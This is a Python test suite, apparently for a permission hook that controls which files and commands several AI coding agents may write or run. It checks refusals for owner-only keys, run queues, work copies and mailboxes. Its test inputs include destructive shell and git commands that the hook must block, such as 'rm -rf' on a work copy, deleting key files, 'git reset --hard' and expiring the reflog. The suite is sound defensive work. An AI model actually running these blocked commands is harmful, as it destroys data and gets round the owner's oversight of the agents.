    old = v + "/Decisions/D-0001 An Old Call.md"
    touch(old, "---\ntype: decision\ntags: [decision]\n---\n\n# D-0001 An Old Call\n\nWhy.\n")

    def write(name, rel, text, code, rule=None):
        expect(name + " [vault Write]", VAULT, "Write", {"file_path": P(rel), "content": text}, code, rule)

    def edit(name, rel, old_s, new_s, code, rule=None):
        expect(name + " [vault Edit]", VAULT, "Edit", {"file_path": P(rel), "old_string": old_s, "new_string": new_s}, code, rule)

    write("v16.2 by: a new decision note with no by: is refused", d, v16_2_decision(""), 2, "DECISION_BY")
    got, err = drive(VAULT, {"tool_name": "Write", "tool_input": {"file_path": P(d), "content": v16_2_decision("")},
                             "cwd": ROOT, "scratchpad_dir": SCRATCH})
    record("v16.2 by: the refusal names the template", got == 2 and "agents/vault/templates/decision.md" in err, err)
    write("v16.2 by: nor with an empty by:", d, v16_2_decision("by:\n"), 2, "DECISION_BY")
    write("v16.2 by: nor filed in a folder", v + "/Decisions/Before phases/D-0004 X.md", v16_2_decision(""), 2, "DECISION_BY")
    write("v16.2 by: nor with front matter that does not close", d, "---\ntype: decision\nby: owner\n# x\n", 2, "DECISION_BY")
    write("v16.2 by: by: owner is written", d, v16_2_decision("by: owner\n"), 0)
    write("v16.2 by: the marked default is written", d, v16_2_decision("by: vault\nby_default: true\n"), 0)
    write("v16.2 by: a design session by its stem", d, v16_2_decision("by: claude_alpha\n"), 0)
    touch(d, v16_2_decision("by: owner\n"))
    edit("v16.2 by: an edit that keeps it", d, "Why.", "Why, in full.", 0)
    edit("v16.2 by: an edit that removes it is refused", d, "by: owner\n", "", 2, "DECISION_BY")
    edit("v16.2 by: nor one that empties it", d, "by: owner", "by:", 2, "DECISION_BY")
    write("v16.2 by: nor a Write over the note without it", d, v16_2_decision(""), 2, "DECISION_BY")
    edit("v16.2 by: an edit the fence cannot apply is refused", d, "no such text", "x", 2, "DECISION_BY")
    edit("v16.2 by: an old note with none is still edited (the backfill is the vault's)", old, "Why.", "Why, again.", 0)
    edit("v16.2 by: and backfilled", old, "type: decision\n", "type: decision\nby: vault\nby_default: true\n", 0)
    write("v16.2 by: a page outside Decisions/ is not held to it", v + "/Specs/Quiet.md", "---\ntype: spec\n---\n", 0)
    B("v16.2 by: a Bash write cannot be judged on its content, and passes", VAULT,
      "printf x > %s" % P(v + "/Decisions/D-0005 Y.md"), 0)


V16_3_ORDER = 7          # built, so no work-order number is written out in the kit


def v16_3_request(sender, task="p1-t2-builders", wo="none"):
    return ("---\ntask: %s\nwo: %s\nfrom: %s\npurpose: install the ledger\ncwd: /tmp\nuser: root\nchanges: a package\n"
            "undo: remove it\nbatch: fix\n---\n\n```sh\ntrue\n```\n" % (task, wo, sender))


def v16_3():
    """v16.3 (K1): a run request filed by the Write tool is judged by fleetruns' own validation, on the content and the
    name it is written under: an invalid one is refused with the problem and its fix, for a name that disagrees with
    task: or wo: the corrected name (mailnames.build). One the fence cannot judge is refused. A Bash write cannot be
    judged on its content: it passes, and the rooms' charter carries the rule."""
    q = "correspondence/runs"
    slug = "install-ledger-1-7-0-into-pipes"
    wrong = q + "/2026-11-07-builders-t2-%s.md" % slug                  # the file says wo: 7, the name none
    right = "2026-11-07-builders-wo%d-%s.md" % (V16_3_ORDER, slug)
    body = v16_3_request("builders", wo=V16_3_ORDER)

    def write(name, rel, text, code, needle=None):
        expect(name + " [builders Write]", "builders", "Write", {"file_path": P(rel), "content": text}, code,
               "RUNS" if code == 2 else None)
        if needle:
            got, err = drive("builders", {"tool_name": "Write", "tool_input": {"file_path": P(rel), "content": text},
                                          "cwd": ROOT, "scratchpad_dir": SCRATCH})
            record(name + ": the refusal says the fix", got == 2 and needle in err, err)

    write("v16.3 runs: a name with no work order is refused", wrong, body, 2,
          "wo: %d, but the name carries none" % V16_3_ORDER)
    write("v16.3 runs: with the corrected name to refile it under", wrong, body, 2, "`%s`" % right)
    write("v16.3 runs: a name with the wrong task is refused", q + "/2026-11-07-builders-t3-%s.md" % slug,
          body.replace("wo: %d" % V16_3_ORDER, "wo: none"), 2, "`2026-11-07-builders-t2-%s.md`" % slug)
    write("v16.3 runs: the corrected name is filed", q + "/" + right, body, 0)
    write("v16.3 runs: any other case, with its fix in words", q + "/2026-11-07-builders-t2-x2.md",
          body.replace("wo: %d" % V16_3_ORDER, "wo: none").replace("user: root\n", "user: root\ncolour: red\n"), 2,
          "unknown field colour")
    write("v16.3 runs: content that is no request is refused", q + "/2026-11-07-builders-t2-x3.md", "y", 2,
          "front matter")
    B("v16.3 runs: a Bash write cannot be judged on its content, and passes", "builders",
      "cat > %s <<'EOF'\nx\nEOF" % P(q + "/2026-11-07-builders-t2-x4.md"), 0)


def v16_4():
    """v16.4: the monitor's remembered devices, <tools_dir>/monitor/devices.json, are the owner's: no agent writes them,
    by any tool, the millwright in an open update window included."""
    record = P("_tools/monitor/devices.json")
    for agent in AGENTS:
        W("v16.4 the devices file is never an agent's", agent, record, 2)
        W("v16.4 nor edited", agent, record, 2, tool="Edit")
        B("v16.4 nor written by Bash", agent, "echo '{}' > %s" % record, 2)
        B("v16.4 nor removed", agent, "rm -f %s" % record, 2)
    m = next(a for a, e in ROSTER.items() if e[0] == "millwright")
    set_window({"release": "v99", "agent": m, "paths": ["builders/CLAUDE.md"], "expires_at": time.time() + 3600})
    W("v16.4 a window does not open it to the millwright", m, record, 2)
    set_window(None)


def v21_1_front_door():
    """v21.1 (K1): the front door's secret, <tools_dir>/monitor/front-door.key, is the owner's: no agent writes it, by
    any tool, the millwright in an open update window included (tools_dir is in no lane)."""
    record = P("_tools/monitor/front-door.key")
    for agent in AGENTS:
        W("v21.1 the front door's secret is never an agent's", agent, record, 2)
        W("v21.1 nor edited", agent, record, 2, tool="Edit")
        B("v21.1 nor written by Bash", agent, "echo x > %s" % record, 2)
        B("v21.1 nor removed", agent, "rm -f %s" % record, 2)
    m = next(a for a, e in ROSTER.items() if e[0] == "millwright")
    set_window({"release": "v99", "agent": m, "paths": ["builders/CLAUDE.md"], "expires_at": time.time() + 3600})
    W("v21.1 a window does not open it to the millwright", m, record, 2)
    set_window(None)


def v2_0_0_copies():
    """v2.0.0 (part 3, K1): a space whose orders have their own copies is written by the kit alone, a copy by the agent whose order it is
    while it is picked, and by a subagent only in the first one it wrote to."""
    config = os.path.join(ROOT, "copies.toml")
    write_config(config)
    with open(config, "a") as h:
        h.write('\n[spaces.clocks]\nroom = "builders"\n[spaces.bells]\nroom = "builders"\nown_copies = false\n'
                '[spaces.chimes]\nroom = "readers"\n[spaces.hands]\nroom = "readers"\n')
    record_ = VAULT_DIR + "/Board/record"
    for number, agent, status, space, copy in ((1, "builders", "picked", "clocks", True), (2, "builders", "picked", "clocks", True),
                                               (3, "builders", "reported", "clocks", True), (4, "readers", "picked", "chimes", True),
                                               (5, "readers", "picked", "hands", False)):
        oid, task = "p1-t%d-wo%d-a-piece" % (number, number), "p1-t%d-%s" % (number, agent)
        touch("%s/orders/%s.json" % (record_, oid), json.dumps(dict({"id": oid, "agent": agent, "status": status, "task": task}, **(
            {"copy": {"space": space, "name": oid}} if copy else {}))))
        touch("%s/tasks/p1-bell1/%s.json" % (record_, task), json.dumps({"id": task, "front": {"component": space}}))
        touch("_copies/%s/%s/a.py" % (space, oid) if copy else "readers/hands/a.py")
    for d in ("builders/clocks", "builders/bells", "readers/chimes", "readers/hands"):
        touch(d + "/a.py")
        os.makedirs(P(d + "/.git"), exist_ok=True)
    one, two, three, four = ("_copies/%s/p1-t%d-wo%d-a-piece" % (s, n, n) for n, s in ((1, "clocks"), (2, "clocks"), (3, "clocks"), (4, "chimes")))
    kw = {"config": config}
    n = "v2.0.0 copies: "
    hand = {"agent_id": "hand", "agent_type": "implementation"}
    W(n + "a room's subagent writes in the copy of its picked order", "builders", P(one + "/b.py"), 0, **hand, **kw)
    W(n + "and edits there", "builders", P(one + "/a.py"), 0, tool="Edit", **hand, **kw)
    for tool in ("Write", "Edit"):                           # part 4, K1: it writes no code itself
        W("v2.0.0 rooms: the room itself writes no code", "builders", P(one + "/b.py"), 2, "COPIES", tool=tool, **kw)
    B("v2.0.0 rooms: nor by a shell", "builders", "echo x > %s" % P(one + "/b.py"), 2, "COPIES", **kw)
    W("v2.0.0 rooms: but the pending list", "builders", P(one + "/pending-requirements.txt"), 0, **kw)
    B("v2.0.0 rooms: by a shell too", "builders", "echo x >> %s" % P(one + "/pending-requirements.txt"), 0, **kw)
    B(n + "and commits there", "builders", "cd %s && git add a.py && git commit -m 'p1-t1-wo1-a-piece: x'" % P(one), 0, **kw)
    B(n + "and brings the branch in", "builders", "git -C %s merge main" % P(one), 0, **kw)
    B(n + "and git removes a file of it", "builders", "git -C %s rm a.py" % P(two), 0, **kw)
    B(n + "and git moves one", "builders", "git -C %s mv a.py c.py" % P(two), 0, **kw)
    W(n + "not in the space's own folder", "builders", P("builders/clocks/a.py"), 2, "COPIES", **kw)
    B(n + "nor by a shell", "builders", "echo x > %s" % P("builders/clocks/a.py"), 2, "COPIES", **kw)
    B(n + "nor by git", "builders", "git -C %s commit -m x" % P("builders/clocks"), 2, "COPIES", **kw)
    B(n + "nor with git's own files", "builders", "rm -f %s" % P("builders/clocks/.git/HEAD"), 2, "COPIES", **kw)
    B(n + "it reads there", "builders", "git -C %s log -3 && cat %s" % (P("builders/clocks"), P("builders/clocks/a.py")), 0, **kw)
    W(n + "its note for its next session", "builders", P("builders/clocks/.factory/handoff.md"), 0, **kw)
    os.makedirs(P("builders/clocks/.factory"), exist_ok=True)
    for cmd in ("git -C %s merge x", "git -C %s reset --hard HEAD~3", "cd %s && git commit -m x"):
        B(n + "and no git from beside the note", "builders", cmd % P("builders/clocks/.factory"), 2, "COPIES", **kw)
    B(n + "but what reads", "builders", "git -C %s log -3" % P("builders/clocks/.factory"), 0, **kw)
    W(n + "a space with copies off is written as before", "builders", P("builders/bells/a.py"), 0, **kw)
    W(n + "beside the spaces, as before", "builders", P("builders/notes.txt"), 0, **kw)
    W(n + "not in the copy of an order that is reported", "builders", P(three + "/a.py"), 2, "COPIES", **kw)
    W(n + "nor of another agent's order", "builders", P(four + "/a.py"), 2, "COPIES", **kw)
    W(n + "nor of no order", "builders", P("_copies/clocks/p1-t9-wo9-gone/a.py"), 2, "COPIES", **kw)
    W(n + "nor beside the copies", "builders", P("_copies/a.py"), 2, "COPIES", **kw)
    B(n + "nor takes one away", "builders", "rm -rf %s" % P(one), 2, "COPIES", **kw)
    B(n + "nor its link to the repository", "builders", "rm %s" % P(one + "/.git"), 2, "COPIES", **kw)
    for agent in ("inspector", "planner", "vault", "indexer", "millwright"):
        W(n + "another agent writes in no copy", agent, P(one + "/a.py"), 2, "COPIES", **kw)
    W(n + "an order begun before the copies ends where it is", "readers", P("readers/hands/a.py"), 0, **kw)
    W(n + "and that alone", "readers", P("readers/chimes/a.py"), 2, "COPIES", **kw)
    for sub, path, code in (("sub1", one, 0), ("sub1", one, 0), ("sub1", two, 2), ("sub2", two, 0), ("sub2", one, 2)):
        W(n + "a subagent's one copy", "builders", P(path + "/a.py"), code, "COPIES", agent_id=sub, agent_type="implementation", **kw)
    for number, half, sub, code in ((1, "tests", "early", 0), (1, "code", "early", 2), (1, "code", "late", 0), (1, "tests", "late", 2)):
        path = "%s/orders/p1-t%d-wo%d-a-piece.json" % (record_, number, number)
        order = {"id": "p1-t1-wo1-a-piece", "agent": "builders", "status": "picked", "task": "p1-t1-builders",
                 "copy": {"space": "clocks", "name": "p1-t1-wo1-a-piece"}}
        touch(path, json.dumps(dict(order, phase=half)))
        W("v2.0.0 rooms: who wrote the tests writes no code", "builders", P(one + "/a.py"), code, "COPIES", agent_id=sub, agent_type="general-purpose", **kw)
        touch(path, json.dumps(order))
    for cmd in ("worktree add ../x", "worktree remove x", "push origin HEAD", "push . HEAD:main", "update-ref refs/heads/main HEAD",
                "remote add x /tmp/x", "remote -v add x /tmp/x", "symbolic-ref HEAD refs/heads/main", "gc", "fetch -u . HEAD:main", "fetch . HEAD:main",
                "pull -q --update-head-ok . main", "switch --ignore-other-worktrees main", "submodule add /tmp/x",
                "checkout -B main HEAD", "switch -C main", "switch -Crelease-2 HEAD", "checkout -qBp1-t2-wo2-a-piece", "branch -m main old", "branch -qD p1-t2-wo2-a-piece", "branch --force main HEAD", "branch --delet --forc p1-t2-wo2-a-piece", "branch --mov main old", "switch --force-cr main",
                "stash", "stash pop", "stash clear", "reflog expire --expire=now --all", "reflog delete stash@{0}", "reflog drop refs/stash",
                "subtree push --prefix=lib origin main", "lfs push origin main"):
        B(n + "git past the copy", "builders", "cd %s && git %s" % (P(one), cmd), 2, "COPIES", **kw)
    for cmd in ("worktree list", "remote -v", "status", "diff main", "log --oneline main..HEAD", "submodule update", "branch -vv", "stash list",
                "checkout main -- a.py", "checkout -bBC-2"):
        B(n + "git that reads", "builders", "cd %s && git %s" % (P(one), cmd), 0, **kw)
    B(n + "a space with copies off is pushed by its room as before", "builders", "git -C %s push origin main" % P("builders/bells"), 0, **kw)
    for sub in ("test-runner", "general-purpose"):
        B(n + "the inspector's subagent runs an order's tests", "inspector", "factory copy test p1-t3-wo3-a-piece tests/test_a.py", 0, agent_id="s9", agent_type=sub, **kw)
        B(n + "and changes nothing of a copy", "inspector", "factory copy submodules p1-t3-wo3-a-piece", 2, "INSPECTOR_SUBAGENT", agent_id="s9", agent_type=sub, **kw)
    for cmd, code in (("copy p1-t3-wo3-a-piece", 0), ("copy test p1-t3-wo3-a-piece tests/test_a.py", 0), ("copy submodules p1-t3-wo3-a-piece", 2)):
        B(n + "a scout may run an order's tests", "builders", "factory " + cmd, code, *(["SUBAGENT_WRITES"] if code else []), agent_id="s8", agent_type="scout", **kw)
    touch("kit/bin/theloop.py")
    for cmd in ("python3 %s work clocks", "%s work clocks", "FACTORY_TOML=/tmp/x.toml python3 -B %s work clocks"):
        B(n + "nor makes the kit's merge", "builders", cmd % P("kit/bin/merging.py"), 2, "OWNER_ONLY", **kw)
    B(n + "nor its push", "builders", "python3 %s work" % P("kit/bin/pushing.py"), 2, "OWNER_ONLY", **kw)
    B(n + "it reads that", "builders", "sed -n 1,20p %s" % P("kit/bin/merging.py"), 0, **kw)
    B(n + "nor from elsewhere", "builders", "git -C %s push origin main" % P("builders/clocks"), 2, "COPIES", **kw)
    B(n + "nor where it cannot be told", "builders", "git -C $D push origin main", 2, "UNRESOLVED", **kw)
    made = P("_tools/fleet/generated-files.jsonl")          # the third review of the copies: what stands in the space stands in a copy of it
    touch("_tools/fleet/generated-files.jsonl", json.dumps({
        "at": "2026-11-20T10:00:00Z", "repository": P("builders/clocks"), "path": P("builders/clocks/src/names.json"), "file": "names.json",
        "source_page": "The Tick Clock", "source_version": "a" * 40, "source_digest": "b" * 64}) + "\n")
    touch(one + "/src/names.json", "{}\n")
    touch(one + "/src/plain.json", "{}\n")
    touch(one + "/CLAUDE.md", "@/kit/builders.md\n\n# Clocks\n")
    try:
        W(n + "a generated file in it is closed", "builders", P(one + "/src/names.json"), 2, "GENERATED", **hand, **kw)
        B(n + "and by a shell", "builders", "rm %s" % P(one + "/src/names.json"), 2, "GENERATED", **hand, **kw)
        B(n + "and with its folder", "builders", "rm -r %s" % P(one + "/src"), 2, "GENERATED", **hand, **kw)
        W(n + "the one beside it is the room's", "builders", P(one + "/src/plain.json"), 0, **hand, **kw)
    finally:
        os.remove(made)
    expect(n + "its page keeps its import line", "builders", "Write", {"file_path": P(one + "/CLAUDE.md"), "content": "@/else.md\n\n# Clocks\n"}, 2, "RULES_UPKEEP", **hand, **kw)
    expect(n + "and changes below it", "builders", "Write", {"file_path": P(one + "/CLAUDE.md"), "content": "@/kit/builders.md\n\n# Clocks, two\n"}, 0, **hand, **kw)
    tidy, runs = "_copies/clocks/housekeeping-20261120-100000", "_tools/housekeeping/runs.json"
    touch(tidy + "/a.py")
    touch(runs, json.dumps({P("builders/clocks"): {"room": "builders", "started": 1, "deadline": 9999999999, "outcome": "open", "copy": P(tidy)}}))
    try:
        W(n + "a room writes in the copy of its housekeeping run", "builders", P(tidy + "/a.py"), 0, **kw)
        W(n + "never its link to the repository", "builders", P(tidy + "/.git"), 2, "COPIES", **kw)
    finally:
        os.remove(P(runs))
    touch(record_ + "/orders/p1-t1-wo1-a-piece.json", "{")
    W(n + "a record that cannot be read refuses", "builders", P(one + "/a.py"), 2, "FAIL_CLOSED", **kw)


def v2_0_0_tracker():
    """v2.0.0 (part 5, K1): the owner's tracker: its key and the record of what is up are no agent's to write."""
    for name in ("tracker.key", "posts.json"):
        record = P("_tools/tracker/" + name)
        for agent in AGENTS:
            W("v2.0.0 the tracker's %s is never an agent's" % name, agent, record, 2)
            B("v2.0.0 nor written by Bash", agent, "echo x > %s" % record, 2)
            B("v2.0.0 nor removed", agent, "rm -f %s" % record, 2)


def v2_0_0_desk():
    """v2.0.0 (part 5, K2): the desk writes no file by any tool, its own folder's included, and nobody writes to it."""
    toml = P("factory.toml")
    with open(toml) as h:
        before = h.read()
    AGENTS["desk"] = "desk"
    os.makedirs(P("desk"), exist_ok=True)
    try:
        with open(toml, "a") as h:
            h.write('\n[agents.desk]\ntype = "desk"\ndir = "desk"\n')
        for path in ("desk/notes.md", "correspondence/vault/2027-01-15-desk-q.md", "correspondence/owner/2027-01-15-desk-q.md",
                     "builders/x.py", VAULT_DIR + "/Home.md", "_tools/tracker/desk.json"):
            W("v2.0.0 the desk writes no file: %s" % path, "desk", P(path), 2, "DESK")
            B("v2.0.0 ... nor by Bash: %s" % path, "desk", "echo x > %s" % P(path), 2, "DESK")
        W("v2.0.0 ... nor edits its own page", "desk", P("desk/CLAUDE.md"), 2, "DESK", tool="Edit")
        B("v2.0.0 the desk's words go by its command", "desk", "factory desk notice q4 --title 'Which clock?' --text 'It reads one of two.'", 0)
        for tool in ("Read", "WebFetch", "Agent", "Skill", "mcp__factory__spec_read"):
            expect("v2.0.0 ... and has no other tool [%s]" % tool, "desk", tool, {"file_path": P("builders/x.py")}, 2, "DESK")
        for agent in ("builders", "vault", "inspector"):
            W("v2.0.0 a letter to the desk reaches nobody [%s]" % agent, agent, P("correspondence/desk/2027-01-15-%s-q.md" % agent), 2,
              "MAILBOX_NOBODYS")
    finally:
        del AGENTS["desk"]
        with open(toml, "w") as h:
            h.write(before)


def v16_5():
    """v16.5: the run requests' numbers, <tools_dir>/fleet/run-numbers.jsonl, are the owner's: no agent writes them, by
    any tool, the millwright in an open update window included (tools_dir is in no lane)."""
    record = P("_tools/fleet/run-numbers.jsonl")
    for agent in AGENTS:
        W("v16.5 the run numbers are never an agent's", agent, record, 2)
        W("v16.5 nor edited", agent, record, 2, tool="Edit")
        B("v16.5 nor appended to by Bash", agent, "echo '{}' >> %s" % record, 2)
        B("v16.5 nor removed", agent, "rm -f %s" % record, 2)
    m = next(a for a, e in ROSTER.items() if e[0] == "millwright")
    set_window({"release": "v99", "agent": m, "paths": ["builders/CLAUDE.md"], "expires_at": time.time() + 3600})
    W("v16.5 a window does not open it to the millwright", m, record, 2)
    set_window(None)


def v16_7():
    """v16.7 (K3): a room's handoff note, <agent dir>/.factory/handoff.md, is its own lane's: it writes it; no other
    agent does, by any tool."""
    note = P("builders/.factory/handoff.md")
    W("v16.7 a room writes its own handoff note", "builders", note, 0)
    W("v16.7 and edits it", "builders", note, 0, tool="Edit")
    for agent in AGENTS:
        if agent == "builders":
            continue
        W("v16.7 no other agent writes it", agent, note, 2)
        B("v16.7 nor by Bash", agent, "echo note > %s" % note, 2)


def v16_8():
    """v16.8 (K6): a run request can be withdrawn. Its requester, and only its requester (the request's own `from:` and
    the sender in its name), moves its waiting request into <runs>/withdrawn/ by a plain `mv`, under the same name, onto
    nothing; then appends one line, `withdrawn: <reason>`, by the Write or Edit tool, whose new text the fence reads. A
    request that is running or has a verdict is not in the queue, so it cannot be withdrawn; nothing else changes."""
    q = "correspondence/runs"
    w = q + "/withdrawn"
    name = "2026-11-13-builders-t2-tag-the-release.md"
    other = "2026-11-13-inspector-t2-tag-the-release.md"
    body = v16_3_request("builders")

    def fresh():
        for d in (w, q + "/running", q + "/handled"):
            shutil.rmtree(P(d), ignore_errors=True)
        os.makedirs(P(w))                                  # `factory init` makes it, beside running/ and handled/
        touch(q + "/" + name, body)
        touch(q + "/" + other, v16_3_request("inspector"))

    fresh()
    B("v16.8 withdraw: the requester moves its waiting request into withdrawn/", "builders",
      "mv %s %s" % (P(q + "/" + name), P(w + "/" + name)), 0)
    fresh()
    B("v16.8 withdraw: or into the folder, by its name", "builders", "mv %s %s/" % (P(q + "/" + name), P(w)), 0)
    fresh()
    for agent in ("readers", "inspector", "vault", "planner", "millwright"):
        B("v16.8 withdraw: no other agent moves it", agent, "mv %s %s" % (P(q + "/" + name), P(w + "/" + name)), 2,
          "RUNS")
    B("v16.8 withdraw: nor the room another's request", "builders",
      "mv %s %s" % (P(q + "/" + other), P(w + "/" + other)), 2, "RUNS")
    B("v16.8 withdraw: nor under another name", "builders",
      "mv %s %s" % (P(q + "/" + name), P(w + "/2026-11-13-builders-t2-other.md")), 2, "RUNS")
    B("v16.8 withdraw: nor anywhere but withdrawn/", "builders",
      "mv %s %s" % (P(q + "/" + name), P(q + "/handled/" + name)), 2, "RUNS")
    B("v16.8 withdraw: nor with cp, which leaves it waiting", "builders",
      "cp %s %s" % (P(q + "/" + name), P(w + "/" + name)), 2, "RUNS")
    touch(w + "/" + name, "already\n")
    B("v16.8 withdraw: nor onto a request already there", "builders",
      "mv %s %s" % (P(q + "/" + name), P(w + "/" + name)), 2, "RUNS")
    B("v16.8 withdraw: nor with a second write to it in the same command", "builders",
      "mv %s %s && echo 'withdrawn: x' >> %s" % (P(q + "/" + name), P(w + "/" + name), P(w + "/" + name)), 2, "RUNS")
    B("v16.8 withdraw: nor another's request beside its own in one mv", "builders",
      "mv %s %s %s/" % (P(q + "/" + name), P(q + "/" + other), P(w)), 2, "RUNS")
    fresh()
    forged = "2026-11-13-builders-t2-forged.md"
    touch(q + "/" + forged, v16_3_request("inspector"))
    B("v16.8 withdraw: nor one whose from: is another's, whatever its name", "builders",
      "mv %s %s" % (P(q + "/" + forged), P(w + "/" + forged)), 2, "RUNS")
    os.remove(P(q + "/" + forged))
    touch(q + "/running/" + name, body)
    os.remove(P(q + "/" + name))
    B("v16.8 withdraw: a running request cannot be withdrawn", "builders",
      "mv %s %s" % (P(q + "/running/" + name), P(w + "/" + name)), 2, "RUNS")
    touch(q + "/handled/" + name, body)
    B("v16.8 withdraw: nor one with a verdict", "builders",
      "mv %s %s" % (P(q + "/handled/" + name), P(w + "/" + name)), 2, "RUNS")
    # the line appended, once, by the requester, by a tool whose new text the fence reads
    touch(w + "/" + name, body)
    last = "true\n```"                                 # the request's last lines, once in it

    def edit(label, agent, old, new, code):
        expect(label + " [%s Edit]" % agent, agent, "Edit",
               {"file_path": P(w + "/" + name), "old_string": old, "new_string": new}, code, "RUNS" if code else None)

    edit("v16.8 withdraw: no other agent appends the reason", "readers", last, last + "\nwithdrawn: superseded", 2)
    edit("v16.8 withdraw: the requester's edit must only append the line", "builders", "purpose: install the ledger",
         "purpose: something else", 2)
    edit("v16.8 withdraw: nor a line of another kind", "builders", last, last + "\nnote: superseded", 2)
    edit("v16.8 withdraw: nor an empty reason", "builders", last, last + "\nwithdrawn: ", 2)
    edit("v16.8 withdraw: the requester appends the reason", "builders", last, last + "\nwithdrawn: superseded", 0)
    expect("v16.8 withdraw: or writes it whole, the request unchanged above it [builders Write]", "builders", "Write",
           {"file_path": P(w + "/" + name), "content": body + "withdrawn: superseded\n"}, 0)
    touch(w + "/" + name, body + "withdrawn: superseded\n")
    edit("v16.8 withdraw: once", "builders", "withdrawn: superseded", "withdrawn: superseded\nwithdrawn: again", 2)
    B("v16.8 withdraw: not by Bash, whose text the fence cannot read", "builders",
      "echo 'withdrawn: x' >> %s" % P(w + "/" + name), 2, "RUNS")
    W("v16.8 withdraw: nothing new is written in withdrawn/", "builders", P(w + "/2026-11-13-builders-t2-new.md"),
      2, "RUNS")
    B("v16.8 withdraw: nor removed from it", "builders", "rm %s" % P(w + "/" + name), 2, "RUNS")
    for d in (w, q + "/running", q + "/handled"):
        shutil.rmtree(P(d), ignore_errors=True)
    os.remove(P(q + "/" + other))


def v16_8_reads():
    """v16.8 (K1, K2): the watcher's records, <tools_dir>/watch/reads.jsonl (a letter's first read, appended by the read
    hook) and pokes.jsonl (factory watch's pokes), are the owner's: no agent writes them, by any tool."""
    for rel in ("_tools/watch/reads.jsonl", "_tools/watch/pokes.jsonl"):
        record = P(rel)
        for agent in AGENTS:
            W("v16.8 the watcher's records are never an agent's", agent, record, 2)
            W("v16.8 nor edited", agent, record, 2, tool="Edit")
            B("v16.8 nor appended to by Bash", agent, "echo '{}' >> %s" % record, 2)
            B("v16.8 nor removed", agent, "rm -f %s" % record, 2)


def v17_3_old_names():
    """v17.3 (K4): a new letter into a folder that is an agent's old name (agents.<stem>.aliases, and the millwright's
    stem, whose mailbox is issues), or that no setting names, is refused, by every tool and every agent, the vault too, and the refusal names the
    mailbox to use."""
    write_config(CONFIG, agents={"vault": ['aliases = ["keeper"]']})
    try:
        for a in ("builders", "planner", "inspector", VAULT):
            W("v17.3 a letter to an old name refused", a, P("correspondence/keeper/2026-11-17-%s-a-question.md" % a), 2,
              "MAILBOX_OLD_NAME")
            B("v17.3 nor by Bash", a, "echo hi > %s" % P("correspondence/keeper/2026-11-17-%s-b.md" % a), 2, "MAILBOX_OLD_NAME")
            W("v17.3 the millwright's stem is an old name: issues is its mailbox", a,
              P("correspondence/millwright/2026-11-17-%s-a-fault.md" % a), 2, "MAILBOX_OLD_NAME")
        got, err = drive("builders", {"tool_name": "Write", "cwd": ROOT, "scratchpad_dir": SCRATCH,
                                      "tool_input": {"file_path": P("correspondence/keeper/2026-11-17-builders-x.md"),
                                                     "content": "y"}})
        record("v17.3 the refusal names the mailbox to use", got == 2 and P("correspondence/vault/") in err, err)
        got, err = drive("builders", {"tool_name": "Write", "cwd": ROOT, "scratchpad_dir": SCRATCH,
                                      "tool_input": {"file_path": P("correspondence/millwright/2026-11-17-builders-x.md"),
                                                     "content": "y"}})
        record("v17.3 and for the millwright, issues", got == 2 and P("correspondence/issues/") in err, err)
        W("v17.3 the current mailbox still takes it", "builders", P("correspondence/vault/2026-11-17-builders-c.md"), 0)
        for a in ("builders", VAULT):                # v2.0.0 (part 5, K5): no chat has a mailbox
            W("v2.0.0 K5: a folder no setting names takes no letter", a, P("correspondence/nobody/2026-11-17-%s-d.md" % a), 2,
              "MAILBOX_NOBODYS")
            expect("v2.0.0 K5: nor by an Edit that makes it [%s Edit]" % a, a, "Edit", {"file_path": P(
                "correspondence/nobody/2026-11-17-%s-f.md" % a), "old_string": "", "new_string": "x"}, 2, "MAILBOX_LETTER_ONLY")
        for box in ("inspector", "runs"):         # what reads a status letter and a run request reads a Write alone
            expect("v2.0.0: a new file in %s/ is made by Write [builders Edit]" % box, "builders", "Edit", {"file_path": P(
                "correspondence/%s/2026-11-17-builders-g.md" % box), "old_string": "", "new_string": "**Verdict:** done"}, 2,
                "RUNS" if box == "runs" else "MAILBOX_LETTER_ONLY")
        B("v2.0.0 K5: nor by Bash", "builders", "echo hi > %s" % P("correspondence/nobody/2026-11-17-builders-e.md"), 2, "MAILBOX_NOBODYS")
    finally:
        write_config(CONFIG)


def v17_4_root_block():
    """v17.4 (K1): the "This factory" block on every agent's page is the kit's. A write that changes anything between the
    markers, or removes or moves one, is refused (ROOT_BLOCK) for every agent, the vault and the planner included,
    and the page's own agent; a write the fence cannot apply to the page to compare is refused; a Bash write to a page
    holding the block is refused. The millwright's page is the kit's whole: refused to everyone, the vault and the
    planner too, outside an open update window that lists it."""
    begin = "<!-- factory: the kit's block. The owner's commands write it; no agent edits these lines. -->"
    end = "<!-- factory: end of the kit's block -->"
    block = "%s\n| | |\n| --- | --- |\n| **Kit** | `kit`, release v17.4 |\n%s\n" % (begin, end)
    page = "@kit/agents/room/charter.md\n\n# builders\n\n## This factory\n\n" + block + "\n## What you own\n\nThe clock.\n"
    for stem in ("builders", VAULT, "millwright"):
        touch(ROOTS + "/%s.md" % stem, page.replace("builders", stem))
    bp, vp, mp = P(ROOTS + "/builders.md"), P(ROOTS + "/vault.md"), P(ROOTS + "/millwright.md")

    def edit(name, agent, path, old, new, code, rule=None):
        expect(name + " [%s Edit]" % agent, agent, "Edit", {"file_path": path, "old_string": old, "new_string": new}, code, rule)

    def write(name, agent, path, text, code, rule=None):
        expect(name + " [%s Write]" % agent, agent, "Write", {"file_path": path, "content": text}, code, rule)

    for a in (VAULT, "planner"):
        # v17.5 (K1): the project's text is the vault's alone; the planner has no lane on a page
        ok, why = (0, None) if a == VAULT else (2, "OUT_OF_LANE")
        edit("v17.4 below the block, the project's text, is the vault's", a, bp, "The clock.", "The clock and its store.", ok, why)
        write("v17.4 the page whole with the block as it is", a, bp, page + "\nMore.\n", ok, why)
        edit("v17.4 the block is the kit's", a, bp, "release v17.4", "release v99", 2, "ROOT_BLOCK")
        write("v17.4 nor by a whole write", a, bp, page.replace("release v17.4", "release v99"), 2, "ROOT_BLOCK")
        edit("v17.4 a marker removed", a, bp, end + "\n", "", 2, "ROOT_BLOCK")
        write("v17.4 a marker moved", a, bp, page.replace(end + "\n", "").replace("The clock.", "The clock.\n" + end), 2,
              "ROOT_BLOCK")
        edit("v17.4 a write the fence cannot apply", a, bp, "no such text", "x", 2, "ROOT_BLOCK")
        write("v17.4 the millwright's page is the kit's whole", a, mp, page.replace("builders", "millwright") + "x\n", 2,
              "ROOT_BLOCK")
        edit("v17.4 even below its block", a, mp, "The clock.", "The clock and its store.", 2, "ROOT_BLOCK")
